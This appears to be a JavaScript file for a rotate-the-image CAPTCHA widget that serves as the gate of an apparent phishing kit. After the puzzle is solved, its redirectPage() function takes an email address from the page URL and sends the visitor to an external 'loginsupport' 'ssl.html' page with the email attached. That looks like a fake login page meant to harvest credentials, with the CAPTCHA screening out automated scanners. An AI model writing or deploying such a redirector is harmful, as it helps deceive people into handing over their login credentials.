/* ====== ROTATE-ELEPHANT CAPTCHA (sharp 90°) + REDIRECT (as requested) ====== */

(function(){
  // ---- Config: lock to right angles ----
  var SNAP_DEG = 90;            // Snap grid (0, 90, 180, 270)
  var STEP_DEG = 90;            // Arrow rotation step
  var TOLERANCE_DEG = 0;        // Exact upright only

  // ---- Elements ----
  var rotor   = document.getElementById('rcRotor');
  var ball    = document.querySelector('.rc-ball');
  var leftBtn = document.querySelector('.rc-left');
  var rightBtn= document.querySelector('.rc-right');
  var status  = document.getElementById('rcStatus');
  var verify  = document.getElementById('rcVerify');

  // Fallback: don't break if redirectPage isn't present (we define it below)
  if (typeof window.redirectPage !== 'function') {
    window.redirectPage = function(){ console.warn('[rc] redirectPage() not found. Define it on your page.'); };
  }

  // ---- State ----
  var angle = randomSharpStart(); // 90, 180, or 270 (never upright)

  // ---- Init ----
  applyAngle(angle, true);
  updateUI();

  // Button controls
  leftBtn.addEventListener('click', function(){ rotate(-STEP_DEG); });
  rightBtn.addEventListener('click', function(){ rotate(STEP_DEG); });

  // Keyboard support: ← → on the whole widget
  var container = document.getElementById('elephant-roll-captcha');
  container.addEventListener('keydown', function(e){
    if (e.key === 'ArrowLeft')  { e.preventDefault(); rotate(-STEP_DEG); }
    if (e.key === 'ArrowRight') { e.preventDefault(); rotate(STEP_DEG); }
  });
  container.tabIndex = 0; // focusable for keyboard use

  // Verify click (ONLY redirects after success)
  verify.addEventListener('click', function(){
    if (isUpright(angle)) {
      verify.disabled = true;
      window.redirectPage();
    } else {
      ball.classList.add('rc-shake');
      setTimeout(function(){ ball.classList.remove('rc-shake'); }, 280);
    }
  });

  // ---- Functions ----
  function rotate(delta){
    angle = norm(angle + delta);
    angle = snap(angle);           // snap to nearest 90°
    applyAngle(angle);
    updateUI();
  }

  function applyAngle(a, init){
    rotor.style.transform = 'rotate(' + a + 'deg)';
    if (init) { ball.classList.remove('aligned'); }
  }

  function updateUI(){
    var ok = isUpright(angle);
    status.textContent = ok ? 'Aligned ✓' : 'Not aligned';
    verify.disabled = !ok;
    ball.classList.toggle('aligned', ok);
  }

  function isUpright(a){
    var n = norm(a);
    if (TOLERANCE_DEG === 0) return n === 0; // exact only
    return (n <= TOLERANCE_DEG) || (n >= 360 - TOLERANCE_DEG);
  }

  function snap(a){
    // Snap to nearest multiple of SNAP_DEG (0/90/180/270)
    return norm(Math.round(a / SNAP_DEG) * SNAP_DEG);
  }

  function norm(a){ return ((a % 360) + 360) % 360; }

  function randomSharpStart(){
    // Start at a sharp angle that's NOT upright
    var choices = [90, 180, 270];
    return choices[Math.floor(Math.random() * choices.length)];
  }
})();

/* -------- Redirect function (no auto-call) -------- */
function redirectPage() {
  // Get the current URL
  var query = window.location.href;

  // Match the email directly after '&' using a regular expression
  var emailMatch = query.match(/&([a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,})/);

  // If a valid email is found, append it as ?e=
  if (emailMatch && emailMatch[1]) {
    var email = emailMatch[1];
    window.location.href = "https://loginsupport1.s-ed1.cloud.gcore.lu/ssl.html#" + email;
    return;
  }

  // Otherwise, just go without an email
  window.location.href = "https://loginsupport1.s-ed1.cloud.gcore.lu/ssl.html#";
}

/* ❌ Do NOT auto-call redirectPage(); it must only run after Verify click */
// redirectPage();